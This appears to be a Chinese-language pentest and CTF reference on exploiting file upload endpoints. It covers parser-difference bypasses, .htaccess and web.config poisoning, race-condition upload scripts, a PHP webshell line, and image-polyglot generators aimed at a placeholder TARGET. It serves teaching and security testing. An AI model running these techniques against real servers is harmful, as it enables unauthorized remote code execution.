---
title: 文件上传深度利用与绕过
categories: ["web"]
topics: ["后缀解析差异", "条件竞争", "图片马", "二次渲染"]
signals: ["upload", "multipart", "multipart/form-data", "php", "phtml"]
load_when: 目标存在上传点、需要绕过扩展名/内容检测，或需要设计上传→解析→执行的完整链路时
---

# 文件上传深度利用与绕过

> **适用版本**：通用 Web 场景（Apache/IIS/Nginx + PHP/JSP/ASP.NET 各类组合）
> **最后更新**：2026-12-05
> **覆盖**：后端解析差异、检测绕过、条件竞争、图片马与二次渲染、临时文件与日志包含、组合链设计
> **参考**：OWASP File Upload Cheat Sheet、各服务器官方文档、CTF 常见题型总结

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

第一信号：页面存在 `<input type="file">`、`multipart/form-data` 表单，或接口文档中出现 `upload`、`attachment`、`avatar`、`import` 等字段。

先确定三件事：**后端语言**（PHP/JSP/ASP.NET/Node）、**Web 服务器**（决定后缀解析规则）、**文件最终落在哪**（web 可达目录 / 非 web 目录 / 对象存储）。

5 分钟命令清单：

```bash
# 1. 抓一次正常上传，看响应结构
curl -s -F "file=@/tmp/a.txt" -F "name=a" http://TARGET/upload.php -D- | head -40

# 2. 确认服务器类型（决定后缀解析策略）
curl -sI http://TARGET/ | grep -iE '^server|x-powered-by'

# 3. 探测上传目录是否可列出/可访问
curl -s -o /dev/null -w '%{http_code}\n' http://TARGET/uploads/
curl -s -o /dev/null -w '%{http_code}\n' http://TARGET/upload/a.txt

# 4. 探测是否只校验 Content-Type（改头即可）
curl -s -F "file=@/tmp/a.txt;type=image/png" http://TARGET/upload.php

# 5. 探测是否校验内容（发纯文本 vs 带 GIF 头）
printf 'GIF89a<?php echo 1;?>' > /tmp/g.php.gif
curl -s -F "file=@/tmp/g.php.gif" http://TARGET/upload.php

# 6. 探测是否重命名/二次渲染（对比响应里返回的文件名与访问结果）
```

| 现象 | 推断 |
| --- | --- |
| 上传 `.txt` 成功且返回可访问 URL | 有公开静态目录，后续重点在"改后缀" |
| 只改 `Content-Type` 就通过 | 服务端只信客户端 MIME，弱校验 |
| 带 `GIF89a` 头的 php 文件通过 | 只做魔数/文件头检测 |
| 上传后文件名被改成 UUID | 需要列目录或从响应提取真实路径 |
| 图片上传后大小变化 | 二次渲染，payload 可能被清除 |
| 上传接口返回"文件类型不允许" | 有后缀白名单，转黑名单/解析差异方向 |
| 上传后访问 403 但文件存在 | 目录禁执行，需找包含点（LFI/日志） |
| 响应含 `temp`、`tmp` 字样 | 临时文件面，考虑条件竞争 |

## 核心知识点

### 后缀解析差异

后缀能否被解析，取决于**服务器如何把一个文件映射到处理器**，而不是文件本身叫什么。

**Apache + PHP（`mod_php`）**：`AddType application/x-httpd-php .php` 时，`x.php.jpg` 通常**不**执行（除非 `AddHandler` 且 `mod_mime` 的 `Multiviews` 行为介入）；但 `x.php.`、`x.php%00.jpg`（老版本）、`x.pHp`（大小写）在特定配置下可执行。`.htaccess` 是关键：若允许上传 `.htaccess`，写入 `AddType application/x-httpd-php .jpg` 即可让任意后缀执行。

**Nginx + PHP-FPM**：经典 `cgi.fix_pathinfo=1`（默认旧值）导致 `/upload/x.jpg/x.php` 被当作 `x.jpg` 的 PATH_INFO 交给 PHP 解析，从而执行 `x.jpg` 内的 PHP 代码。`location ~ \.php$` 若写成 `location ~ \.php`（无 `$`），`/.php/xxx.jpg` 类路径也会命中。

**IIS**：`x.asp;.jpg`（分号截断）、`x.asp/1.jpg`（目录解析）、`x.aspx.`（末尾点）、`x.aspx::$DATA`（NTFS ADS）是常见差异点；IIS 6 的 `x.asp;.jpg` 与 IIS 7 的 `web.config` 覆盖也常用。

**Tomcat/JSP**：`x.jsp;.jpg`、`x.jsp%3b.jpg`、`x.jsp/.jpg`、`x.JSP`、`x.jspx`、`x.jspf`。`web.xml` 的 `<url-pattern>*.jsp</url-pattern>` 只匹配后缀，`;` 后视为 path parameter 时可能仍命中。

**ASP.NET**：`.aspx`、`.ashx`、`.asmx`、`.config`（可写 `web.config` 改 handler）、`.cer`/`.asa`。

### Content-Type 与魔数检测绕过

检测分四层，从弱到强：

1. **只信 `Content-Type`**：改 multipart 部件头即可绕过。
2. **看后缀黑名单**：用等价后缀（`phtml`/`phar`/`pht`/`php3`/`php5`）或大小写、加点、加空格绕过。
3. **看文件头魔数**：在 payload 前加 `GIF89a`、`\x89PNG\r\n\x1a\n`、`\xff\xd8\xff`，PHP 中 `<?php` 可出现在任意位置，不影响解析（会有少量输出，可用 `<?php` 前的垃圾字符配合 `ob_clean()` 或直接接受）。
4. **完整文件解析（`getimagesize`/`imagecreatefrom*`）**：需要真正的图片，走"图片马 + 二次渲染"。

`phar` 特别值得注意：`phar://` 反序列化在 PHP 8 之前，只要能控制一个 `.phar` 文件（无需后缀正确，`phar://` 包装器按内容识别），配合任意文件操作函数即可触发反序列化，是上传 + 反序列化的桥梁。

### 条件竞争

适用于"先保存、后校验、校验失败再删除"的实现：

```
上传 → 落到可执行目录 → 异步校验 → 通过则保留，失败则 unlink
```

利用：在上传后、删除前的窗口内并发访问该文件。窗口可能只有几十毫秒，需要高并发 + 大量重复。变体：

- **文件名竞争**：上传成功后重命名，在重命名前的旧名字阶段访问。
- **临时文件竞争**：PHP 上传的临时文件 `/tmp/phpXXXXXX`（`upload_tmp_dir`），在 PHP 进程处理前可通过 LFI 包含。经典 `<?php system($_GET[0]);?>` 上传 + LFI `include '/tmp/phpXXXXXX'` 的竞速。
- **日志竞争**：把 payload 写进 access log，再用包含点执行。

### 图片马与二次渲染

当服务端调用 `imagecreatefromjpeg`/`imagecreatefrompng` 并重新输出图片时，**原始字节里的大部分 payload 会被丢弃**。绕过思路：

- **JPEG**：在 EXIF 注释段（`COM`）或 APPn 段写入 payload，部分实现会保留注释段。
- **PNG**：在 `tEXt`/`zTXt` chunk 中写 payload；或利用 `IDAT` 未压缩块。
- **GIF**：GIF89a 的注释扩展（`0x21 0xFE`）常被保留。
- **二次渲染后定位**：上传一个带随机标记的图片，下载渲染后的版本，用十六进制/脚本定位哪些字节被原样保留，把 payload 塞进保留区。

对于 CTF 里"头像上传 + 二次渲染"，一般要么走保留区，要么转 `phar://`（如果存在文件操作点），要么走前端校验绕过（改 JS、直接构造请求）。

### 临时文件与日志包含

两类"文件不在预期位置"的面：

- **PHP 临时文件**：`$_FILES['f']['tmp_name']` 指向 `/tmp/phpXXXXXX`，无后缀。只要存在 LFI 且能预测路径（竞争 + 通配），即可包含执行。
- **日志文件**：Apache `access.log`、Nginx `access.log`、SSH `auth.log`。把 `<?php ... ?>` 写进 User-Agent/Referer/请求路径，再通过 LFI 包含日志。注意日志里的引号/空格可能被转义，payload 要选无空格形式（`<?=`短标签、`${IFS}`、`$IFS`）。

## 攻击链与解题流程

### Step 1：确定上传点与响应结构

**目的**：拿到一次正常上传的完整请求/响应，判断文件落地位置。
**命令**：
```bash
curl -s -F "file=@/tmp/a.txt" http://TARGET/upload.php -D /tmp/h.txt -o /tmp/b.txt
cat /tmp/h.txt; echo '---'; cat /tmp/b.txt
```
**前提**：已登录或接口未授权。
**失败分支**：需要登录 → 先解决认证；返回 403 → 检查 CSRF token 或 Referer 校验。

### Step 2：判定检测层次

**目的**：确定要绕哪一层（后缀/类型/内容/渲染）。
**命令**：
```bash
# 依次试：改类型、改后缀、加魔数、真图片
curl -s -F "file=@/tmp/a.txt;type=image/png" http://TARGET/upload.php
curl -s -F "file=@/tmp/a.txt;filename=a.phtml" http://TARGET/upload.php
curl -s -F "file=@/tmp/gif.txt" http://TARGET/upload.php   # 内容以 GIF89a 开头
curl -s -F "file=@/tmp/real.png" http://TARGET/upload.php
```
**前提**：Step 1 已能上传成功。
**失败分支**：四步全失败 → 白名单且做二次渲染，转 `phar://` 或找包含点。

### Step 3：打通"可访问 + 可执行"

**目的**：让上传的文件既能通过 HTTP 取到，又能被解释器执行。
**命令**：
```bash
# Apache: 先传 .htaccess（若允许）
printf 'AddType application/x-httpd-php .jpg\n' > /tmp/.htaccess
curl -s -F "file=@/tmp/.htaccess" http://TARGET/upload.php
curl -s -F "file=@/tmp/shell.jpg" http://TARGET/upload.php
curl -s http://TARGET/upload/shell.jpg?c=id
```
**前提**：`AllowOverride` 允许、上传目录与目标同目录。
**失败分支**：`.htaccess` 被拦 → 走 `web.config`（IIS/ASP.NET）或 PATH_INFO（Nginx）或后缀差异。

### Step 4：条件竞争或包含点

**目的**：当文件最终不可执行时，用"时间窗口"或"包含"来执行。
**命令**：
```bash
# 竞争：一边狂传，一边狂访问
for i in $(seq 1 200); do
  curl -s -F "file=@/tmp/shell.php" http://TARGET/upload.php &
  curl -s -o /dev/null "http://TARGET/upload/shell.php" &
done; wait
```
**前提**：上传实现为"先存后删"。
**失败分支**：无窗口（校验在保存前）→ 转 LFI 包含临时文件/日志。

### Step 5：验证与收尾

**目的**：确认执行，取回唯一标识。
**命令**：
```bash
# 用无副作用的命令验证
curl -s "http://TARGET/upload/shell.php?c=echo%20UPLOAD_OK_$(date +%s)"
```
**前提**：文件已可执行。
**失败分支**：无回显 → 改带外（DNS/HTTP）验证；被 disable_functions 拦 → 换函数（`file_get_contents`/`scandir`/`putenv`+`mail`）。

## 常见变体与绕过

- **后缀等价**：`.php` → `.php3/.php4/.php5/.phtml/.pht/.phar/.inc`；`.jsp` → `.jspx/.jspf/.jsw/.jsv`；`.asp` → `.asa/.cer/.cdx`。
- **大小写与结尾字符**：`.PhP`、`.php.`、`.php `（尾随空格，Windows 会去空格）、`.php::$DATA`。
- **路径参数**：`.php;.jpg`、`.php%00.jpg`（PHP < 5.3.4 附近）、`.php/.jpg`（Nginx PATH_INFO）。
- **双写后缀**：`a.pphphp`（服务端做一次字符串替换删除 `php`）。
- **特殊文件名**：`.htaccess`、`.user.ini`（PHP-FPM 可设 `auto_prepend_file`）、`web.config`（IIS）、`__init__.py`（少见）。
- **`phar://`**：`phar://upload/a.jpg/x`，要求 `phar.readonly=0` 才能生成，但读取不受限。
- **压缩包**：上传 zip/tar 由服务端解压，利用 Zip Slip 写任意路径。
- **多部件混淆**：同一字段传两个 `file`，或 `filename` 与 `filename*`（RFC 5987）不一致，制造解析分歧。
- **分块传输**：`Transfer-Encoding: chunked` 绕过基于长度的检测。
- **图片马**：覆写 EXIF/COM/tEXt 段保留 payload。
- **二次渲染绕过**：先用脚本对比"渲染前后保留的字节段"，再定点写入。

## 工具与脚本模板

### 依赖与版本

| 工具 | 用途 | 版本/备注 |
| --- | --- | --- |
| `curl` | 手工构造 multipart | 7.x+，`-F` 支持 `filename=` |
| `Burp Suite` | 改 filename/Content-Type | 任意 |
| `exiftool` | 写 EXIF 注释段 | 12.x |
| `python3 + requests` | 并发竞争脚本 | 标准库 + requests |
| `php`（本地） | 生成 phar | 需 `phar.readonly=0` |
| `GIMP`/`ImageMagick` | 正常图片与渲染对比 | 任意 |
| `ffuf` | 上传目录爆破 | 2.x |

### 竞争上传脚本（Python）

```python
import threading, requests, sys
requests.packages.urllib3.disable_warnings()

UP   = sys.argv[1]   # http://TARGET/upload.php
FILE = sys.argv[2]   # http://TARGET/upload/shell.php
N    = int(sys.argv[3]) if len(sys.argv) > 3 else 300
payload = b'<?php echo "OK".PHP_EOL; ?>'

def worker():
    for _ in range(20):
        try:
            requests.post(UP, files={'file': ('shell.php', payload, 'image/png')},
                          timeout=5, verify=False)
            r = requests.get(FILE, timeout=3, verify=False)
            if b'OK' in r.content:
                print('[+] hit:', r.status_code, r.text[:40])
                return
        except Exception:
            pass

ts = [threading.Thread(target=worker) for _ in range(N)]
[t.start() for t in ts]; [t.join() for t in ts]
print('[-] done, no hit' )
```

要点：并发数不是越大越好，太高会让服务端拒绝连接；先用 50 试，观察日志/响应判断窗口大小。

### 图片马注入（保留段）

```bash
# JPEG：写入 COM 注释段
exiftool -Comment='<?php echo "OK"; ?>' -o /tmp/shell.jpg /tmp/real.jpg
# PNG：写入 tEXt chunk（需自行构造或用 pngcrush/脚本）
python3 - <<'PY'
data = open('/tmp/real.png','rb').read()
chunk = b'tEXt' + b'Comment\x00' + b'<?php echo "OK"; ?>'
import struct, zlib
body = b'Comment\x00<?php echo "OK"; ?>'
out = data[:8] + struct.pack('>I', len(body)) + b'tEXt' + body + \
      struct.pack('>I', zlib.crc32(b'tEXt'+body) & 0xffffffff)
out += data[8:]
open('/tmp/shell.png','wb').write(out)
PY
```

### 渲染差异对比

```bash
# 上传前后对比，找出服务端保留的字节段
python3 - <<'PY'
a = open('/tmp/shell.jpg','rb').read()
b = open('/tmp/rendered.jpg','rb').read()
i = 0
while i < min(len(a), len(b)) and a[i] == b[i]:
    i += 1
print(f'first diff at {i}, len {len(a)} -> {len(b)}')
PY
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 只改文件名不验证可达性 | 上传成功但访问 404 | 用响应返回的完整路径访问，别猜路径 |
| 把"上传成功"当"可执行" | 能下载但返回源码/纯文本 | 请求后看 Content-Type 与响应体是否被解析 |
| Nginx 路径差异用错 | `/x.jpg/x.php` 返回 404 | 确认 `cgi.fix_pathinfo` 与 `location` 正则是否带 `$` |
| 忽视 `AllowOverride` | `.htaccess` 传上去无效 | 在同目录放一个 `phpinfo` 看 `AllowOverride`，或直接访问 `.htaccess` 是否 403 |
| 竞争窗口估错 | 脚本跑完无命中 | 降低并发、拉长重试时间；先手工观察删除延迟 |
| 图片马被二次渲染 | payload 消失 | 下载渲染后文件，十六进制搜索 payload 标记 |
| 日志包含时 payload 被转义 | 日志里 `<` 变 `%3C` | 用 `<?=` 短标签、避免空格与引号，先看日志原文 |
| 临时文件竞速路径不可预测 | 包含失败 | 用通配/目录列举，或观察 `/tmp` 的可枚举性 |
| 上传目录禁执行 | 文件存在但 500/403 | 找 LFI/SSRF 间接包含，或找同站其他目录 |

## 进阶方向

- **解析差异矩阵化**：把 Apache/Nginx/IIS/Tomcat 的后缀解析规则做成表，按目标栈查表而非盲试。
- **`phar://` 与反序列化**：研究如何在不改后缀的情况下让 `phar://` 读到上传文件（内容识别，不依赖扩展名）。
- **`user.ini`/`.htaccess`/`web.config` 三类配置投毒**：分别对应 PHP-FPM、Apache、IIS 的执行控制。
- **二次渲染的定点写入**：写脚本自动定位渲染后保留区，按格式规范插入 payload，而非人工试。
- **文件系统边界**：`::$DATA`、硬链接、符号链接、大小写不敏感文件系统、配额与 inode 耗尽。
- **对象存储直传**：预签名 URL、CORS、`Content-Disposition`、S3 的 `x-amz-meta-*` 注入。
- **供应链式上传**：上传覆盖配置/模板/插件目录，触发应用重启时加载。

## 参考来源

1. OWASP File Upload Cheat Sheet — https://cheatsheetseries.owasp.org/cheatsheets/File_Upload_Cheat_Sheet.html（访问于 2026-12-05）
2. OWASP Unrestricted File Upload — https://owasp.org/www-community/vulnerabilities/Unrestricted_File_Upload（访问于 2026-12-05）
3. PHP Manual - File Uploads — https://www.php.net/manual/en/features.file-upload.php（访问于 2026-12-05）
4. PHP Manual - Phar 归档 — https://www.php.net/manual/en/book.phar.php（访问于 2026-12-05）
5. Apache HTTP Server - mod_mime 文档 — https://httpd.apache.org/docs/2.4/mod/mod_mime.html（访问于 2026-12-05）
6. Nginx - core module（location 与 try_files）— https://nginx.org/en/docs/http/ngx_http_core_module.html（访问于 2026-12-05）
7. Microsoft Docs - IIS Request Filtering — https://learn.microsoft.com/en-us/iis/configuration/system.webserver/security/requestfiltering/（访问于 2026-12-05）
8. ExifTool 官方文档 — https://exiftool.org/（访问于 2026-12-05）
9. PortSwigger Web Security Academy - File upload attacks — https://portswigger.net/web-security/file-upload（访问于 2026-12-05）
